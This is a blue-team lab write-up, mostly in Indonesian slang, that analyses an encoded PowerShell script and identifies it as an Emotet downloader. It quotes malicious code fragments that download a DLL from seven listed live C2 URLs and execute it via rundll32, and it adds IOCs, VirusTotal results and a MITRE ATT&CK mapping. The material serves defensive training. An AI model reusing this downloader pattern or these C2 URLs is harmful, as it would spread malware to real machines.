# Malicious PowerShell Analysis — BTLO

> **Platform:** Blue Team Labs Online
> **Category:** Endpoint Forensics
> **Difficulty:** Medium
> **Status:** ✅ Completed
> **Date:** 2026-12-21
> **Time Spent:** ~1.5 jam

---

## 📌 Prolog

Jaringan perusahaan besar bernama GothamLegend berhasil dikompromikan setelah salah satu karyawannya membuka email phishing yang berisi malware. Kerusakan yang ditimbulkan cukup kritikal dan bikin business-wide disruption. GothamLegend akhirnya menghubungi tim IR pihak ketiga buat bantu investigasi. Gue di sini berperan sebagai anggota tim IR itu — satu-satunya bukti yang ada cuma sebuah PowerShell script yang sudah di-encode. Tugasnya: decode script tersebut dan identifikasi malware apa yang bertanggung jawab atas serangan ini.

Tactics yang terlibat: Defense Impairment, Credential Access.
Tools yang dipakai: Text Editor, CyberChef.

---

## 🎯 Scenario

Jaringan GothamLegend kena compromise setelah employee-nya kebuka email phishing berisi malware. Dampaknya kritikal sampai ganggu operasional bisnis secara menyeluruh, sampai akhirnya mereka harus narik third-party IR team buat investigasi. Sebagai bagian dari tim IR, yang dipegang cuma satu encoded PowerShell script — dari situ harus di-decode dan ditelusuri sampai ketemu nama malware-nya.

---

## ❓ Questions

1. What security protocol is being used for the communication with a malicious domain?
2. What directory does the obfuscated PowerShell create? (Starting from \HOME\)
3. What file is being downloaded (full name)?
4. What is used to execute the downloaded file?
5. What is the domain name of the URI ending in '/6F2gd/'
6. Based on the analysis of the obfuscated code, what is the name of the malware?

---

## 🔍 Answer & Walkthrough

Script-nya di-decode dari base64 pakai CyberChef, hasilnya obfuscated PowerShell yang penuh string splitting, format operator (`-f`), dan junk variable buat nyusahin static analysis. Setelah di-deobfuscate manual, ketauan alurnya: bikin staging directory, set TLS, download payload DLL dari 7 hardcoded C2 URL, lalu eksekusi via `rundll32`.

### 1. What security protocol is being used for the communication with a malicious domain?

Di baris `[System.Net.ServicePointManager]::SecurityProtocol = 'Tls12'`, protokol komunikasi ke C2 domain dipaksa pakai TLS 1.2 — biasanya dipakai attacker biar koneksi outbound-nya nggak diblok sama security control yang masih stuck di protokol lama.

**Proof:**
```powershell
[sYSteM.net.seRVIcepOintMaNAGer]::sEcuRITYproTocol = 'Tls12';
```

**Jawaban:** `TLS 1.2`

---

### 2. What directory does the obfuscated PowerShell create? (Starting from \HOME\)

Baris `[System.IO.Directory]::CreateDirectory($HOME + '\Db_bh30\Yf5be5g\')` bikin staging folder dengan nama random di dalam `$HOME` — tempat ini yang nantinya dipakai buat nyimpen payload hasil download.

**Proof:**
```powershell
[SYsTeM.io.DIrECtORY]::cREAtedIRECTORy($HOME + '\Db_bh30\Yf5be5g\');
```

**Jawaban:** `\Db_bh30\Yf5be5g\`

---

### 3. What file is being downloaded (full name)?

Variable `$Imd1yck` di-assign ke `"$HOME\Db_bh30\Yf5be5g\A69S.dll"` — ini full path tujuan download, jadi nama file yang di-download adalah DLL dengan nama random juga.

**Proof:**
```powershell
$Swrp6tc = 'A69S';
$X27H='C33O';
$Imd1yck= "$HOME\Db_bh30\Yf5be5g\A69S.dll";
```

**Jawaban:** `A69S.dll`

---

### 4. What is used to execute the downloaded file?

Setelah file berhasil di-download dan ukurannya divalidasi (`.Length -ge 35698` byte), dieksekusi lewat `rundll32 $Imd1yck, Control_RunDLL` — classic System Binary Proxy Execution, DLL-nya dijalanin pakai binary Windows yang legit biar nggak mencurigakan.

**Proof:**
```powershell
(&('New-Object') SysTem.nEt.WEBcLIeNT).doWNlOaDFIlE"($Bm5pw6z, $Imd1yck);
$Z10L='A92Q';
If ((&('Get-Item') $Imd1yck).lenGTH -ge 35698) {&('rundll32') $Imd1yck,((Control_RunDLL).TOStRiNG()
$R65I='Z09B';
```

**Jawaban:** `rundll32`

---

### 5. What is the domain name of the URI ending in '/6F2gd/'

Dari array `$B9fhbyv` yang isinya 7 hardcoded C2 URL, URL terakhir yang path-nya berakhiran `/6F2gd/` adalah `http://wm.mcdevelop.net/content/6F2gd/`.

**Proof:**
```powershell
$B9fhbyv=@(
    'https://admintk.com/wp-admin/L/'
    'https://mikegeerinck.com/c/YYsa/'
    'http://freelancerwebdesignerhyderabad.com/cgi-bin/S/'
    'http://etdog.com/wp-content/nu/'
    'https://www.hintup.com.br/wp-content/dE/'
    'http://www.stmarouns.nsw.edu.au/paypal/b8G/'
    'http://wm.mcdevelop.net/content/6F2gd/'
);
```

**Jawaban:** `wm.mcdevelop.net`

---

### 6. Based on the analysis of the obfuscated code, what is the name of the malware?

Kombinasi dari pola-pola ini — staging directory dengan nama random, heavy string obfuscation, 7 C2 URL fallback buat download payload DLL, dan eksekusi via `rundll32` dengan exported function `Control_RunDLL` — adalah signature khas dari PowerShell downloader stage milik Emotet.

Buat konfirmasi, ke-7 domain C2 dicek satu-satu ke VirusTotal. Score deteksinya beda-beda, tapi semuanya tetap ke-flag minimal oleh 1 vendor sebagai malicious/malware/phishing:

| Domain | VT Detection | Tag Relevan |
|--------|--------------|-------------|
| `admintk.com` | 4/92 malicious | `known infection source`, `potential-c2` |
| `mikegeerinck.com` | 3/92 malicious | - |
| `freelancerwebdesignerhyderabad.com` | 6/92 malicious | `top-1M` |
| `etdog.com` | 8/92 malicious | `Malicious (alphaMountain.ai)`, `spyware and malware` |
| `www.hintup.com.br` | 1/92 malicious | - |
| `www.stmarouns.nsw.edu.au` | 3/92 malicious | - |
| `wm.mcdevelop.net` | 3/92 malicious | `spyware and malware`, `Phishing and Other Frauds` |

![VirusTotal - admintk.com](./assets/vt-admintk.png)
![VirusTotal - mikegeerinck.com](./assets/vt-mikegeerinck.png)
![VirusTotal - freelancerwebdesignerhyderabad.com](./assets/vt-freelancerwebdesignerhyderabad.png)
![VirusTotal - etdog.com](./assets/vt-etdog.png)
![VirusTotal - hintup.com.br](./assets/vt-hintup.png)
![VirusTotal - stmarouns.nsw.edu.au detection](./assets/vt-stmarouns-detection.png)
![VirusTotal - mcdevelop.net](./assets/vt-mcdevelop.png)

Clincher-nya ada di tab **Relations** domain `stmarouns.nsw.edu.au` — di situ ada 81 **Communicating Files**, dan mayoritasnya adalah MS Word Document dengan nama `emotet_e2_*.doc` (detection rate 41-48/63), yang langsung konfirmasi domain ini emang bagian dari infrastruktur delivery/C2 Emotet.

![VirusTotal - stmarouns.nsw.edu.au relations: Communicating Files Emotet](./assets/vt-stmarouns-relations-emotet.png)

**Jawaban:** `Emotet`

---

## 🚨 Key Findings / IOCs

| Tipe | Value | VT Score | Keterangan |
|------|-------|----------|------------|
| File | `A69S.dll` | - | Payload yang di-download & dieksekusi via rundll32 |
| Domain (C2) | `admintk.com` | 4/92 | C2 URL 1 — `/wp-admin/L/` |
| Domain (C2) | `mikegeerinck.com` | 3/92 | C2 URL 2 — `/c/YYsa/` |
| Domain (C2) | `freelancerwebdesignerhyderabad.com` | 6/92 | C2 URL 3 — `/cgi-bin/S/` |
| Domain (C2) | `etdog.com` | 8/92 | C2 URL 4 — `/wp-content/nu/` |
| Domain (C2) | `www.hintup.com.br` | 1/92 | C2 URL 5 — `/wp-content/dE/` |
| Domain (C2) | `www.stmarouns.nsw.edu.au` | 3/92 | C2 URL 6 — `/paypal/b8G/`, relation ke 81 file `emotet_e2_*.doc` |
| Domain (C2) | `wm.mcdevelop.net` | 3/92 | C2 URL 7 — `/content/6F2gd/` |
| Malware Family | `Emotet` | - | Berdasarkan pola downloader stage + relation file di VirusTotal |

---

## 🗺️ MITRE ATT&CK Mapping

| Tactic | Technique | ID | Keterangan |
|--------|-----------|----|------------|
| Initial Access | Phishing: Spearphishing Attachment | T1566.001 | Employee GothamLegend buka email phishing berisi malware |
| Execution | User Execution: Malicious File | T1204.002 | User trigger eksekusi payload lewat attachment phishing |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 | Payload dijalankan sebagai obfuscated PowerShell script |
| Defense Evasion | Obfuscated Files or Information: Encrypted/Encoded File | T1027.013 | Script di-encode base64 sebelum dieksekusi |
| Defense Evasion | Obfuscated Files or Information: Command Obfuscation | T1027.010 | String splitting/format operator buat nyamarin cmdlet & command |
| Defense Evasion | Data Obfuscation: Junk Data | T1001.001 | Junk variable & dead code buat nyusahin analysis |
| Defense Evasion | System Binary Proxy Execution: Rundll32 | T1218.011 | Payload DLL dieksekusi via rundll32 biar nyamar jadi proses legit |
| Command and Control | Application Layer Protocol: Web Protocols | T1071.001 | C2 communication lewat HTTP/HTTPS dengan TLS 1.2 |
| Command and Control | Fallback Channels | T1008 | 7 hardcoded C2 URL dicoba satu-satu sampai berhasil |
| Command and Control | Ingress Tool Transfer | T1105 | Download payload `A69S.dll` dari C2 server |

---

## 📋 Summary — Attacker Behavior & Todo

### Attacker Behavior

Serangan dimulai dari phishing email yang berhasil bikin employee GothamLegend buka attachment berbahaya (T1566.001, T1204.002). Attachment itu men-trigger obfuscated PowerShell script yang udah di-encode base64 (T1027.013) dan dipenuhi junk code serta command obfuscation (T1001.001, T1027.010) buat nyusahin static analysis.

Begitu di-decode, script bikin staging directory `\Db_bh30\Yf5be5g\` di `$HOME`, set TLS 1.2 buat komunikasi aman ke C2 (T1071.001), lalu nyoba download payload `A69S.dll` dari 7 domain C2 secara berurutan sampai salah satu berhasil (T1008, T1105). Setelah ukuran file hasil download divalidasi, payload dieksekusi via `rundll32` dengan exported function `Control_RunDLL` (T1218.011) — pola yang khas dari Emotet downloader stage. Validasi ke VirusTotal nunjukin ke-7 domain C2 sama-sama ke-flag malicious, dan domain `stmarouns.nsw.edu.au` punya relation langsung ke puluhan file `emotet_e2_*.doc` yang mempertegas kalau ini memang infrastruktur Emotet.

### Todo / Follow-up

- [x] Decode obfuscated PowerShell script pakai CyberChef
- [x] Telusuri security protocol & domain yang dipakai buat C2 communication
- [x] Identifikasi directory, downloaded file, dan mekanisme eksekusinya
- [x] Mapping URI `/6F2gd/` ke domain asal
- [x] Tentuin nama malware berdasarkan hasil analisis obfuscated code
- [x] Cross-check 7 domain C2 ke VirusTotal buat validasi reputasi & campaign terkait
- [ ] Pelajari lebih lanjut varian Emotet loader lain yang pakai teknik proxy execution serupa

---

## 📚 References

- [Deobfuscating PowerShell: Putting the Toothpaste Back in the Tube](https://malware.news/t/deobfuscating-powershell-putting-the-toothpaste-back-in-the-tube/23509)

---

*Writeup ini dibuat sebagai bagian dari perjalanan belajar Blue Team / SOC Analyst.*
